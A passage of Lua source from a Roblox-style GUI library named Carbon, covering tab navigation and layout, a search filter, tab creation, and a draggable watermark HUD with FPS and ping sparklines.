        BackgroundColor3 = CarbonTheme.Accent,
        BorderSizePixel = 0,
        Active = false,
        ZIndex = baseZ + 2,
        Parent = navPill,
      })
      bindColor(navAccent, "BackgroundColor3", "Accent")
      roundCorners(navAccent, 999)

      navLiquid = createLiquid(navPill, function(a, b)
        if tabLayoutMode == "Side" then
          navPill.Position = UDim2.fromOffset(currentNavFixedPos or 0, math.floor(a + 0.5))
          navPill.Size = UDim2.fromOffset(currentNavFixedSize or 0, math.max(8, math.floor(b - a + 0.5)))
        else
          navPill.Position = UDim2.fromOffset(math.floor(a + 0.5), currentNavFixedPos or 0)
          navPill.Size = UDim2.fromOffset(math.max(8, math.floor(b - a + 0.5)), currentNavFixedSize or 0)
        end
      end)

      placeNav = function(animate)
        if not activeTabBtn or not activeTabBtn.Parent or not activeTabBtn.Visible then
          if navPill then navPill.Visible = false end
          return
        end
        if not tabBarWrap or not tabBarWrap.Visible then
          return
        end
        local sc = math.max(uiScale and uiScale.Scale or 1, 0.01)
        local rel = (activeTabBtn.AbsolutePosition - tabBarWrap.AbsolutePosition) / sc
        local size = activeTabBtn.AbsoluteSize / sc
        if size.X < 2 or size.Y < 2 then
          return
        end
        navPill.Visible = true
        if tabLayoutMode == "Side" then
          currentNavFixedPos = math.floor(rel.X + 0.5)
          currentNavFixedSize = math.floor(size.X + 0.5)
          navAccent.AnchorPoint = Vector2.new(0, 0.5)
          navAccent.Position = UDim2.new(0, 3, 0.5, 0)
          navAccent.Size = UDim2.new(0, 3, 0.54, 0)
          navLiquid.to(rel.Y, rel.Y + size.Y, animate and winFrame.Visible)
        else
          currentNavFixedPos = math.floor(rel.Y + 0.5)
          currentNavFixedSize = math.floor(size.Y + 0.5)
          navAccent.AnchorPoint = Vector2.new(0.5, 1)
          navAccent.Position = UDim2.new(0.5, 0, 1, -1)
          navAccent.Size = UDim2.new(0.65, 0, 0, 2)
          navLiquid.to(rel.X, rel.X + size.X, animate and winFrame.Visible)
        end
      end

      if tabNavScroll then
        trackConn(tabNavScroll:GetPropertyChangedSignal("CanvasPosition"):Connect(function()
          placeNav(false)
        end))
        trackConn(tabNavScroll:GetPropertyChangedSignal("AbsoluteSize"):Connect(function()
          placeNav(false)
        end))
      end
      if tabListLayout then
        trackConn(tabListLayout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
          placeNav(false)
        end))
      end
      if uiScale then
        trackConn(uiScale:GetPropertyChangedSignal("Scale"):Connect(function()
          placeNav(false)
        end))
      end
      trackConn(winFrame:GetPropertyChangedSignal("AbsoluteSize"):Connect(function()
        placeNav(false)
      end))
    end

    local function ensureTabVisible(tabBtn)
      if not tabNavScroll then return end
      local sc = math.max(uiScale and uiScale.Scale or 1, 0.01)
      if tabLayoutMode == "Side" then
        local scrollY = tabNavScroll.CanvasPosition.Y
        local viewH = tabNavScroll.AbsoluteWindowSize.Y / sc
        if viewH <= 0 then return end
        local btnY = (tabBtn.AbsolutePosition.Y - tabNavScroll.AbsolutePosition.Y) / sc + scrollY
        local btnH = tabBtn.AbsoluteSize.Y / sc
        if btnY < scrollY + 4 then
          animate(tabNavScroll, 0.22, { CanvasPosition = Vector2.new(0, math.max(0, btnY - 4)) }, Enum.EasingStyle.Quart)
        elseif (btnY + btnH) > (scrollY + viewH - 4) then
          local maxScroll = math.max(0, tabNavScroll.AbsoluteCanvasSize.Y - viewH)
          local targetY = math.clamp((btnY + btnH) - viewH + 4, 0, maxScroll)
          animate(tabNavScroll, 0.22, { CanvasPosition = Vector2.new(0, targetY) }, Enum.EasingStyle.Quart)
        end
      else
        local scrollX = tabNavScroll.CanvasPosition.X
        local viewW = tabNavScroll.AbsoluteWindowSize.X / sc
        if viewW <= 0 then return end
        local btnX = (tabBtn.AbsolutePosition.X - tabNavScroll.AbsolutePosition.X) / sc + scrollX
        local btnW = tabBtn.AbsoluteSize.X / sc
        if btnX < scrollX + 6 then
          animate(tabNavScroll, 0.22, { CanvasPosition = Vector2.new(math.max(0, btnX - 6), 0) }, Enum.EasingStyle.Quart)
        elseif (btnX + btnW) > (scrollX + viewW - 6) then
          local maxScroll = math.max(0, tabNavScroll.AbsoluteCanvasSize.X - viewW)
          local targetX = math.clamp((btnX + btnW) - viewW + 6, 0, maxScroll)
          animate(tabNavScroll, 0.22, { CanvasPosition = Vector2.new(targetX, 0) }, Enum.EasingStyle.Quart)
        end
      end
    end

    local pageCurtain = nil
    if contentBody then
      pageCurtain = makeUI("Frame", {
        Name = "CarbonPageCurtain",
        Size = UDim2.fromScale(1, 1),
        BackgroundColor3 = CarbonTheme.Base,
        BackgroundTransparency = 1,
        BorderSizePixel = 0,
        Visible = false,
        ZIndex = baseZ + 25,
        Parent = contentBody,
      })
      bindColor(pageCurtain, "BackgroundColor3", "Base")
      roundCorners(pageCurtain, CarbonTheme.Corner)
    end

    local pageRevealToken = 0
    local function revealPage(page)
      if not pageCurtain then return end
      pageCurtain.Visible = true
      pageCurtain.BackgroundTransparency = 0.45
      pageRevealToken += 1
      local token = pageRevealToken
      local tw = tweenSvc:Create(
        pageCurtain,
        TweenInfo.new(0.24, Enum.EasingStyle.Cubic, Enum.EasingDirection.Out),
        { BackgroundTransparency = 1 }
      )
      tw.Completed:Connect(function()
        if pageRevealToken == token then
          pageCurtain.Visible = false
        end
      end)
      tw:Play()
    end

    local function styleTabItem(tabBtn, indicator, mode)
      local isSide = mode == "Side"
      if isSide then
        local sideBtnH = userInput.TouchEnabled and 34 or 28
        tabBtn.AutomaticSize = Enum.AutomaticSize.None
        tabBtn.Size = UDim2.new(1, 0, 0, sideBtnH)
        tabBtn.TextXAlignment = Enum.TextXAlignment.Left
        local p = tabBtn:FindFirstChildOfClass("UIPadding")
        if p then
          p.PaddingLeft = UDim.new(0, 12)
          p.PaddingRight = UDim.new(0, 8)
        end
        if indicator then
          indicator.AnchorPoint = Vector2.new(0, 0.5)
          indicator.Position = UDim2.new(0, 3, 0.5, 0)
          indicator.Size = UDim2.new(0, 3, 0.54, 0)
        end
      else
        local topBtnH = userInput.TouchEnabled and 28 or 24
        tabBtn.AutomaticSize = Enum.AutomaticSize.X
        tabBtn.Size = UDim2.new(0, 0, 0, topBtnH)
        tabBtn.TextXAlignment = Enum.TextXAlignment.Center
        local p = tabBtn:FindFirstChildOfClass("UIPadding")
        if p then
          p.PaddingLeft = UDim.new(0, 10)
          p.PaddingRight = UDim.new(0, 10)
        end
        if indicator then
          indicator.AnchorPoint = Vector2.new(0.5, 1)
          indicator.Position = UDim2.new(0.5, 0, 1, -1)
          indicator.Size = UDim2.new(0.65, 0, 0, 2)
        end
      end
    end

    syncTabAlignment = function()
      if not tabListLayout or not tabNavScroll then
        return
      end
      if tabLayoutMode == "Side" then
        tabListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Left
      elseif tabListLayout.AbsoluteContentSize.X <= math.max(0, tabNavScroll.AbsoluteSize.X - 4) then
        tabListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
      else
        tabListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Left
      end
    end

    if tabNavScroll and tabListLayout then
      trackConn(tabNavScroll:GetPropertyChangedSignal("AbsoluteSize"):Connect(syncTabAlignment))
      trackConn(tabListLayout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(syncTabAlignment))
    end

    applyTabLayout = function(mode, curW)
      if isSubwindow or not tabBarWrap or not searchWrapBar or not contentBody then
        return
      end
      tabLayoutMode = (mode == "Top") and "Top" or "Side"
      local pad = CarbonTheme.Pad
      local searchH = userInput.TouchEnabled and 32 or 28
      local tabBarH = userInput.TouchEnabled and 38 or 34
      local w = curW or (winFrame.AbsoluteSize.X / math.max(uiScale.Scale, 0.01))

      if collapsed then
        if sidebarFrame then sidebarFrame.Visible = false end
        if topBar then
          topBar.Position = UDim2.fromOffset(0, 0)
          topBar.Size = UDim2.new(1, 0, 0, headerH)
        end
        if topDivider then
          topDivider.Position = UDim2.fromOffset(0, headerH)
          topDivider.Size = UDim2.new(1, 0, 0, 1)
        end
        if logoBadge then logoBadge.Visible = true end
        if headerTitleLbl then headerTitleLbl.Visible = w >= 325 end
        if activeTabTitleLbl then activeTabTitleLbl.Visible = false end
        if lockBtn then lockBtn.Visible = true end
        return
      end

      if tabLayoutMode == "Side" then
        local sideW = math.clamp(math.floor(w * 0.28), 118, 146)
        if sidebarFrame then
          sidebarFrame.Visible = true
          sidebarFrame.Size = UDim2.new(0, sideW, 1, 0)
        end
        if topBar then
          topBar.Position = UDim2.fromOffset(sideW, 0)
          topBar.Size = UDim2.new(1, -sideW, 0, headerH)
        end
        if topDivider then
          topDivider.Position = UDim2.fromOffset(sideW, headerH)
          topDivider.Size = UDim2.new(1, -sideW, 0, 1)
        end
        if logoBadge then logoBadge.Visible = false end
        if headerTitleLbl then headerTitleLbl.Visible = false end
        if lockBtn then lockBtn.Visible = false end
        local showTabTitle = (w - sideW) >= 245
        if activeTabTitleLbl then activeTabTitleLbl.Visible = showTabTitle end

        tabBarWrap.Visible = true
        tabBarWrap.Position = UDim2.fromOffset(8, 60)
        tabBarWrap.Size = UDim2.new(0, sideW - 16, 1, -152)
        tabBarWrap.BackgroundTransparency = 1
        if tabBarStroke then tabBarStroke.Enabled = false end
        tabNavScroll.ScrollingDirection = Enum.ScrollingDirection.Y
        tabNavScroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
        if tabNavPad then
          tabNavPad.PaddingLeft = UDim.new(0, 2)
          tabNavPad.PaddingRight = UDim.new(0, 2)
          tabNavPad.PaddingTop = UDim.new(0, 2)
          tabNavPad.PaddingBottom = UDim.new(0, 2)
        end
        if tabListLayout then
          tabListLayout.FillDirection = Enum.FillDirection.Vertical
          tabListLayout.VerticalAlignment = Enum.VerticalAlignment.Top
          tabListLayout.Padding = UDim.new(0, 4)
        end
        local inlineH = userInput.TouchEnabled and 28 or 26
        local ctrlBtnW = userInput.TouchEnabled and 28 or 26
        local searchLeft = sideW + (showTabTitle and 112 or 12)
        searchWrapBar.Visible = true
        searchWrapBar.Position = UDim2.fromOffset(searchLeft, math.floor((headerH - inlineH) / 2))
        searchWrapBar.Size = UDim2.new(1, -(searchLeft + ctrlBtnW * 2 + 22), 0, inlineH)
        contentBody.Position = UDim2.fromOffset(sideW, headerH + 1)
        contentBody.Size = UDim2.new(1, -sideW, 1, -(headerH + 1))
      else
        if sidebarFrame then sidebarFrame.Visible = false end
        if topBar then
          topBar.Position = UDim2.fromOffset(0, 0)
          topBar.Size = UDim2.new(1, 0, 0, headerH)
        end
        if topDivider then
          topDivider.Position = UDim2.fromOffset(0, headerH)
          topDivider.Size = UDim2.new(1, 0, 0, 1)
        end
        if logoBadge then logoBadge.Visible = true end
        if headerTitleLbl then headerTitleLbl.Visible = w >= 325 end
        if activeTabTitleLbl then activeTabTitleLbl.Visible = false end
        if lockBtn then lockBtn.Visible = true end

        tabBarWrap.Visible = true
        tabBarWrap.Position = UDim2.fromOffset(pad, headerH + 7)
        tabBarWrap.Size = UDim2.new(1, -pad * 2, 0, tabBarH)
        tabBarWrap.BackgroundTransparency = 0
        if tabBarStroke then tabBarStroke.Enabled = true end
        tabNavScroll.ScrollingDirection = Enum.ScrollingDirection.X
        tabNavScroll.AutomaticCanvasSize = Enum.AutomaticSize.X
        if tabNavPad then
          tabNavPad.PaddingLeft = UDim.new(0, 5)
          tabNavPad.PaddingRight = UDim.new(0, 5)
          tabNavPad.PaddingTop = UDim.new(0, 0)
          tabNavPad.PaddingBottom = UDim.new(0, 0)
        end
        if tabListLayout then
          tabListLayout.FillDirection = Enum.FillDirection.Horizontal
          tabListLayout.VerticalAlignment = Enum.VerticalAlignment.Center
          tabListLayout.Padding = UDim.new(0, 5)
        end
        local searchTop = headerH + 7 + tabBarH + 6
        searchWrapBar.Visible = true
        searchWrapBar.Position = UDim2.fromOffset(pad, searchTop)
        searchWrapBar.Size = UDim2.new(1, -pad * 2, 0, searchH)
        local bodyTop = searchTop + searchH + 4
        contentBody.Position = UDim2.fromOffset(0, bodyTop)
        contentBody.Size = UDim2.new(1, 0, 1, -bodyTop)
      end

      for _, t in ipairs(tabs) do
        styleTabItem(t.btn, t.bar, tabLayoutMode)
      end
      syncTabAlignment()
      if placeNav then
        task.defer(function() placeNav(false) end)
      end
    end

    function winApi:SetTabLayout(mode)
      applyTabLayout(mode)
      task.defer(clampWindowLayout)
      if placeNav then
        task.defer(function() placeNav(false) end)
      end
    end

    local function applySearchFilter()
      if not activeTabScroll or not searchBox then
        return
      end
      local query = string.lower((searchBox.Text or ""):gsub("^%s+", ""):gsub("%s+$", ""))
      for _, sec in ipairs(activeTabScroll:GetChildren()) do
        if sec:IsA("Frame") and sec.Name == "CarbonSection" then
          local anyMatch = false
          for _, child in ipairs(sec:GetChildren()) do
            if child:IsA("Frame") and child.Name ~= "SectionHeader" then
              local st = child:GetAttribute("CarbonSearchText")
              if query == "" then
                child.Visible = true
                anyMatch = true
              elseif st and st:find(query, 1, true) then
                child.Visible = true
                anyMatch = true
              else
                child.Visible = false
              end
            end
          end
          sec.Visible = query == "" or anyMatch
        end
      end
    end

    if searchBox then
      trackConn(searchBox:GetPropertyChangedSignal("Text"):Connect(applySearchFilter))
    end

    function winApi:AddTab(tabName)
      local tabIdx = #tabs + 1
      local navH = userInput.TouchEnabled and 28 or 24

      local tabBtn = makeUI("TextButton", {
        Size = UDim2.new(0, 0, 0, navH),
        AutomaticSize = Enum.AutomaticSize.X,
        BackgroundColor3 = CarbonTheme.Sel,
        BackgroundTransparency = 1,
        Font = CarbonTheme.FontMed,
        Text = tabName or ("Tab " .. tabIdx),
        TextColor3 = CarbonTheme.SubText,
        TextSize = 12,
        TextTransparency = 0,
        TextXAlignment = Enum.TextXAlignment.Center,
        AutoButtonColor = false,
        BorderSizePixel = 0,
        LayoutOrder = tabIdx,
        ZIndex = baseZ + 6,
        Parent = tabNavScroll,
      })
      addPadding(tabBtn, 10, 10, 0, 0)
      roundCorners(tabBtn, 8)

      local indicator = makeUI("Frame", {
        AnchorPoint = Vector2.new(0.5, 1),
        Position = UDim2.new(0.5, 0, 1, -1),
        Size = UDim2.new(0.65, 0, 0, 2),
        BorderSizePixel = 0,
        Visible = false,
        ZIndex = baseZ + 7,
        Parent = tabBtn,
      })
      bindColor(indicator, "BackgroundColor3", "Accent")
      roundCorners(indicator, 999)
      styleTabItem(tabBtn, indicator, tabLayoutMode)

      local pageFrame = makeUI("Frame", {
        Size = UDim2.fromScale(1, 1),
        BackgroundTransparency = 1,
        Visible = false,
        Parent = tabPagesContainer,
      })
      local pageScroll = createTabScroll(pageFrame)
      pageFrame.Parent = nil

      local activeSec = nil
      local tabApi = { Instance = pageFrame, Button = tabBtn }
      local function getSec()
        if not activeSec then
          activeSec = createSectionCard(pageScroll, nil)
        end
        return activeSec
      end
      controlMixin.attach(tabApi, getSec)

      function tabApi:AddSection(title)
        activeSec = createSectionCard(pageScroll, title)
        return { Instance = activeSec }
      end

      function tabApi:AddWindowToggle(wOpts)
        return createWindowToggleControl(getSec(), wOpts)
      end

      local function selectThisTab()
        if activeTabBtn == tabBtn and pageFrame.Visible then
          return
        end
        local isFirst = activeTabBtn == nil
        activeTabBtn = tabBtn
        for _, t in next, tabs, nil do
          t.page.Visible = false
          t.page.Parent = nil
          if t.bar then t.bar.Visible = false end
          t.btn.BackgroundTransparency = 1
          t.btn.TextTransparency = 0
          t.btn.ZIndex = baseZ + 6
          animate(t.btn, 0.15, { TextColor3 = CarbonTheme.SubText, TextTransparency = 0 })
        end
        pageFrame.Parent = tabPagesContainer
        pageFrame.Visible = true
        tabBtn.BackgroundTransparency = 1
        tabBtn.TextTransparency = 0
        tabBtn.TextColor3 = CarbonTheme.Text
        tabBtn.ZIndex = baseZ + 7
        animate(tabBtn, 0.15, { TextColor3 = CarbonTheme.Text, TextTransparency = 0 })
        if activeTabTitleLbl then
          activeTabTitleLbl.Text = string.upper(tabBtn.Text or "")
        end
        activeTabScroll = pageScroll
        applySearchFilter()

        if placeNav then
          placeNav(not isFirst)
        end
        ensureTabVisible(tabBtn)
        if not isFirst then
          revealPage(pageFrame)
        end
      end

      trackConn(tabBtn.MouseEnter:Connect(function()
        if activeTabBtn ~= tabBtn then
          animate(tabBtn, 0.15, { TextColor3 = CarbonTheme.Text, TextTransparency = 0 })
        end
      end))
      trackConn(tabBtn.MouseLeave:Connect(function()
        if activeTabBtn ~= tabBtn then
          animate(tabBtn, 0.15, { TextColor3 = CarbonTheme.SubText, TextTransparency = 0 })
        end
      end))
      trackConn(tabBtn:GetPropertyChangedSignal("AbsolutePosition"):Connect(function()
        if activeTabBtn == tabBtn and placeNav then
          placeNav(false)
        end
      end))
      trackConn(tabBtn:GetPropertyChangedSignal("AbsoluteSize"):Connect(function()
        if activeTabBtn == tabBtn and placeNav then
          placeNav(false)
        end
      end))
      trackConn(tabBtn.MouseButton1Click:Connect(selectThisTab))
      tabs[#tabs + 1] = { page = pageFrame, bar = indicator, btn = tabBtn, api = tabApi }
      if #tabs == 1 then
        selectThisTab()
      end
      function tabApi:Select()
        selectThisTab()
      end
      return tabApi
    end

    function winApi:Toggle(vis)
      if vis == nil then
        vis = not winFrame.Visible
      end
      setVisible(winFrame, vis)
      if (vis or winFrame.Visible) and placeNav then
        task.defer(function() placeNav(false) end)
      end
    end

    --// =========================================================================
    --// Hybrid Telemetry HUD Watermark (Neptune accent stripe + mini sparklines)
    --// =========================================================================
    function winApi:Watermark(wmOpts)
      wmOpts = wmOpts or {}
      local barH = 44
      local barW = 340
      local sampleCap = 40
      local sparkCap = 10
      local wmScale = userInput.TouchEnabled and 0.85 or 1
      local expanded = false

      local wmFrame = makeUI("Frame", {
        Name = "CarbonHubWatermark",
        Position = wmOpts.Position or UDim2.fromOffset(14, 14),
        Size = UDim2.fromOffset(barW, barH),
        BackgroundTransparency = 1,
        BorderSizePixel = 0,
        ZIndex = 14,
        Parent = uiRoot,
      })
      if wmScale ~= 1 then
        makeUI("UIScale", { Scale = wmScale, Parent = wmFrame })
      end

      local pill = makeUI("Frame", {
        Name = "CarbonHudBar",
        Size = UDim2.new(1, 0, 0, barH),
        BorderSizePixel = 0,
        ClipsDescendants = true,
        ZIndex = 14,
        Parent = wmFrame,
      })
      bindColor(pill, "BackgroundColor3", "Base")
      roundCorners(pill, CarbonTheme.Corner)
      addBorder(pill, 1.3, true)

      local leftGlow = makeUI("Frame", {
        Position = UDim2.fromOffset(0, 8),
        Size = UDim2.fromOffset(3, barH - 16),
        BackgroundColor3 = colorWhite,
        BorderSizePixel = 0,
        ZIndex = 16,
        Parent = pill,
      })
      roundCorners(leftGlow, 999)
      registerGradient(makeUI("UIGradient", {
        Rotation = 90,
        Color = getGradientColors("edge"),
        Parent = leftGlow,
      }), "edge")

      local glassSheen = makeUI("Frame", {
        Size = UDim2.fromScale(1, 1),
        BackgroundColor3 = colorWhite,
        BorderSizePixel = 0,
        ZIndex = 17,
        Parent = pill,
      })
      roundCorners(glassSheen, CarbonTheme.Corner)
      makeUI("UIGradient", {
        Rotation = 20,
        Transparency = NumberSequence.new({
          NumberSequenceKeypoint.new(0, 1),
          NumberSequenceKeypoint.new(0.45, 0.96),
          NumberSequenceKeypoint.new(0.55, 0.92),
          NumberSequenceKeypoint.new(1, 1),
        }),
        Parent = glassSheen,
      })

      local dragHandle = makeUI("TextButton", {
        Name = "WatermarkDragHandle",
        Size = UDim2.fromOffset(148, barH),
        Text = "",
        AutoButtonColor = false,
        BackgroundTransparency = 1,
        ZIndex = 18,
        Parent = wmFrame,
      })

      local miniLogo = logoTexture
        and makeUI("ImageLabel", {
          Position = UDim2.fromOffset(10, 10),
          Size = UDim2.fromOffset(24, 24),
          BackgroundTransparency = 1,
          Image = logoTexture,
          ZIndex = 15,
          Parent = pill,
        })
        or createCarbonLogo(pill, 24)
      miniLogo.Position = UDim2.fromOffset(10, 10)

      local titleLbl = makeUI("TextLabel", {
        Name = "WatermarkName",
        Position = UDim2.fromOffset(40, 5),
        Size = UDim2.fromOffset(102, 17),
        BackgroundTransparency = 1,
        Font = CarbonTheme.FontBold,
        Text = wmOpts.Name or CarbonTheme.Name,
        TextSize = 13,
        TextColor3 = CarbonTheme.Text,
        TextXAlignment = Enum.TextXAlignment.Left,
        TextTruncate = Enum.TextTruncate.AtEnd,
        ZIndex = 15,
        Parent = pill,
      })
      styleAccentText(titleLbl)

      local verBadge = makeUI("Frame", {
        Position = UDim2.fromOffset(40, 24),
        Size = UDim2.fromOffset(38, 14),
        BackgroundColor3 = CarbonTheme.Accent2,
        BackgroundTransparency = 0.8,
        BorderSizePixel = 0,
        ZIndex = 15,
        Parent = pill,
      })
      roundCorners(verBadge, 5)
      bindColor(makeUI("UIStroke", {
        Thickness = 1,
        ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
        Parent = verBadge,
      }), "Color", "Accent2")

      local verLbl = makeUI("TextLabel", {
        Name = "WatermarkVersion",
        Size = UDim2.fromScale(1, 1),
        BackgroundTransparency = 1,
        Font = CarbonTheme.FontBold,
        Text = wmOpts.Version or CarbonTheme.Version,
        TextSize = 9,
        TextColor3 = CarbonTheme.Accent2,
        TextXAlignment = Enum.TextXAlignment.Center,
        ZIndex = 16,
        Parent = verBadge,
      })
      bindColor(verLbl, "TextColor3", "Accent2")

      local statsZone = makeUI("Frame", {
        Position = UDim2.fromOffset(146, 0),
        Size = UDim2.new(1, -150, 1, 0),
        BackgroundTransparency = 1,
        ZIndex = 15,
        Parent = pill,
      })

      local function makeStatSlot(btnName, xScale, iconName, themeKey)
        local btn = makeUI("TextButton", {
          Name = btnName,
          Position = UDim2.fromScale(xScale, 0),
          Size = UDim2.fromScale(0.5, 1),
          Text = "",
          AutoButtonColor = false,
          BackgroundTransparency = 1,
          ZIndex = 16,
          Parent = statsZone,
        })
        bindColor(makeUI("Frame", {
          Position = UDim2.new(0, 0, 0.2, 0),
          Size = UDim2.new(0, 1, 0.6, 0),
          BorderSizePixel = 0,
          ZIndex = 15,
          Parent = btn,
        }), "BackgroundColor3", "Stroke")

        local icon = drawMetricIcon(btn, iconName, 14, themeKey)
        icon.Position = UDim2.new(0, 7, 0, 6)

        local valLbl = bindColor(makeUI("TextLabel", {
          Name = "Value",
          Position = UDim2.fromOffset(24, 4),
          Size = UDim2.new(1, -28, 0, 16),
          BackgroundTransparency = 1,
          Font = CarbonTheme.FontBold,
          Text = "--",
          TextSize = 11,
          TextColor3 = CarbonTheme.SubText,
          TextXAlignment = Enum.TextXAlignment.Left,
          ZIndex = 15,
          Parent = btn,
        }), "TextColor3", "SubText")

        local sparkHolder = makeUI("Frame", {
          Position = UDim2.fromOffset(24, 23),
          Size = UDim2.new(1, -30, 0, 14),
          BackgroundTransparency = 1,
          ZIndex = 15,
          Parent = btn,
        })
        local bars, hist = {}, {}
        for bIdx = 1, sparkCap do
          local bar = bindColor(makeUI("Frame", {
            AnchorPoint = Vector2.new(0, 1),
            Position = UDim2.new(0, (bIdx - 1) * 5, 1, 0),
            Size = UDim2.fromOffset(3, 2),
            BorderSizePixel = 0,
            ZIndex = 15,
            Parent = sparkHolder,
          }), "BackgroundColor3", "Stroke")
          roundCorners(bar, 1)
          bars[bIdx] = bar
          hist[bIdx] = 0
        end
        return btn, valLbl, bars, hist
      end

      local fpsBtn, fpsValLbl, fpsBars, fpsHist = makeStatSlot("FPSButton", 0, "monitor", "Accent")
      local pingBtn, pingValLbl, pingBars, pingHist = makeStatSlot("Ping", 0.5, "signal", "Accent2")

      local function pushSpark(bars, hist, frac, col)
        table.remove(hist, 1)
        table.insert(hist, { f = frac, c = col })
        for idx, bar in ipairs(bars) do
          local item = hist[idx]
          if type(item) == "table" then
            bar.Size = UDim2.fromOffset(3, math.max(2, math.floor(item.f * 13 + 0.5)))
            bar.BackgroundColor3 = item.c
            bar.BackgroundTransparency = 0.55 - 0.55 * (idx / sparkCap)
          end
        end
      end

      local drawer = makeUI("Frame", {
        Name = "PerformanceDetails",
        Position = UDim2.fromOffset(0, barH + 6),
        Size = UDim2.new(1, 0, 1, -barH - 6),
        BorderSizePixel = 0,
        Visible = false,
        ClipsDescendants = true,
        ZIndex = 14,
        Parent = wmFrame,
      })
      bindColor(drawer, "BackgroundColor3", "Base")
      roundCorners(drawer, CarbonTheme.Corner)
      addBorder(drawer, 1.2, true)

      local drawerContent = makeUI("Frame", {
        Name = "PerformanceContent",
        Position = UDim2.fromOffset(10, 10),
        Size = UDim2.new(1, -20, 1, -20),
        BackgroundTransparency = 1,
        ClipsDescendants = true,
        ZIndex = 15,
        Parent = drawer,
      })
      local plotArea = makeUI("Frame", {
        Name = "LinePlot",
        Position = UDim2.fromOffset(0, 46),
        Size = UDim2.new(1, 0, 1, -46),
        BackgroundTransparency = 1,
        ClipsDescendants = true,
        ZIndex = 15,
        Parent = drawerContent,
      })

      local metricDefs = {}
      for idx, spec in ipairs({ { "fps", "FPS", "Accent", "fps" }, { "ping", "Data ping", "Accent2", "ms" } }) do
        local box = makeUI("Frame", {
          Position = UDim2.fromScale((idx - 1) * 0.5, 0),
          Size = UDim2.new(0.5, -3, 0, 44),
          BackgroundTransparency = 1,
          ZIndex = 15,
          Parent = drawerContent,
        })
        bindColor(makeUI("TextLabel", {
          Size = UDim2.new(1, 0, 0, 14),
          BackgroundTransparency = 1,
          Font = CarbonTheme.FontBold,
          Text = spec[2],
          TextSize = 10,
          TextColor3 = CarbonTheme[spec[3]],
          TextXAlignment = Enum.TextXAlignment.Left,
          ZIndex = 15,
          Parent = box,
        }), "TextColor3", spec[3])

        drawMetricIcon(box, "arrow-down", 11, spec[3]).Position = UDim2.fromOffset(0, 16)
        drawMetricIcon(box, "arrow-up", 11, spec[3]).Position = UDim2.new(0.5, 0, 0, 18)

        local lowLbl = bindColor(makeUI("TextLabel", {
          Position = UDim2.fromOffset(14, 15),
          Size = UDim2.new(0.5, -14, 0, 14),
          BackgroundTransparency = 1,
          Font = CarbonTheme.Font,
          Text = "--",
          TextSize = 10,
          TextColor3 = CarbonTheme[spec[3]],
          TextXAlignment = Enum.TextXAlignment.Left,
          ZIndex = 15,
          Parent = box,
        }), "TextColor3", spec[3])

        local highLbl = bindColor(makeUI("TextLabel", {
          Position = UDim2.new(0.5, 14, 0, 15),
          Size = UDim2.new(0.5, -14, 0, 14),
          BackgroundTransparency = 1,
          Font = CarbonTheme.Font,
          Text = "--",
          TextSize = 10,
          TextColor3 = CarbonTheme[spec[3]],
          TextXAlignment = Enum.TextXAlignment.Left,
          ZIndex = 15,
          Parent = box,
        }), "TextColor3", spec[3])

        local axisLbl = bindColor(makeUI("TextLabel", {
          Position = UDim2.fromOffset(0, 31),
          Size = UDim2.new(1, 0, 0, 11),
          BackgroundTransparency = 1,
          Font = CarbonTheme.Font,
          Text = "Waiting for samples",
          TextSize = 9,
          TextColor3 = CarbonTheme.SubText,
          TextXAlignment = Enum.TextXAlignment.Left,
          ZIndex = 15,
          Parent = box,
        }), "TextColor3", "SubText")

        local segs = {}
        for sIdx = 1, sampleCap - 1 do
          segs[sIdx] = bindColor(makeUI("Frame", {
            Name = spec[1] .. "Line" .. sIdx,
            AnchorPoint = Vector2.new(0.5, 0.5),
            BorderSizePixel = 0,
            Visible = false,
            ZIndex = 15,
            Parent = plotArea,
          }), "BackgroundColor3", spec[3])
          roundCorners(segs[sIdx], 1)
        end
        metricDefs[idx] = { key = spec[1], unit = spec[4], low = lowLbl, high = highLbl, axis = axisLbl, segments = segs }
      end

      local baseWmPos = wmFrame.Position
      local lastWmPos, clampingWm = nil, false
      local function clampWatermark()
        if clampingWm or not wmFrame.Parent then
          return
        end
        clampingWm = true
        if wmFrame.Position ~= lastWmPos then
          baseWmPos = wmFrame.Position
        end
        local sc = math.max(uiScale.Scale, 0.01)
        local view = getViewport()
        local w = math.min(barW, math.max(1, math.floor((view.X - 16) / sc)))
        local pushY = 0
        if userInput.TouchEnabled and winFrame.Visible and view.X / sc < w * wmScale + 324 then
          pushY = math.min(32, math.floor(view.Y / sc * 0.45)) + 8
        end
        local h = expanded and math.min(barH + 114, math.floor((view.Y - 16) / sc) - pushY) or barH
        local sz = UDim2.fromOffset(w, h)
        if wmFrame.Size ~= sz then
          wmFrame.Size = sz
        end
        local scaledW, scaledH = w * wmScale, h * wmScale
        local ox = baseWmPos.X.Scale * uiRoot.Size.X.Offset
        local oy = baseWmPos.Y.Scale * uiRoot.Size.Y.Offset
        local minX = math.ceil(8 / sc - ox)
        local minY = math.ceil(8 / sc - oy)
        local maxX = math.max(minX, math.floor((view.X - 8) / sc - scaledW - ox))
        local maxY = math.max(minY, math.floor((view.Y - 8) / sc - scaledH - oy - (expanded and pushY or 0)))
        local cx = math.clamp(baseWmPos.X.Offset, minX, maxX)
        local cy = math.clamp(baseWmPos.Y.Offset, minY, maxY)
        lastWmPos = UDim2.new(baseWmPos.X.Scale, cx, baseWmPos.Y.Scale, cy)
        if wmFrame.Position ~= lastWmPos then
          wmFrame.Position = lastWmPos
        end
        carbonState.watermarkMetrics = { x = ox + cx, y = oy + cy, width = scaledW, height = scaledH, expanded = expanded }
        clampingWm = false
        if carbonState._mainClamp then
          carbonState._mainClamp()
        end
      end

      local samples = { fps = {}, ping = {} }
      local elapsed = 0
      local function refreshTelemetryPanel()
        if not wmFrame.Parent then
          return
        end
        drawer.Visible = expanded
        wmFrame.Size = UDim2.fromOffset(barW, expanded and (barH + 114) or barH)
        clampWatermark()
        for _, m in ipairs(metricDefs) do
          local vals = samples[m.key]
          local lo, hi = math.huge, 0
          for _, v in ipairs(vals) do
            lo = math.min(lo, v)
            hi = math.max(hi, v)
          end
          if #vals > 0 then
            m.low.Text = string.format("%.0f", lo)
            m.high.Text = string.format("%.0f", hi)
            m.axis.Text = m.unit
          end
          for i, seg in ipairs(m.segments) do
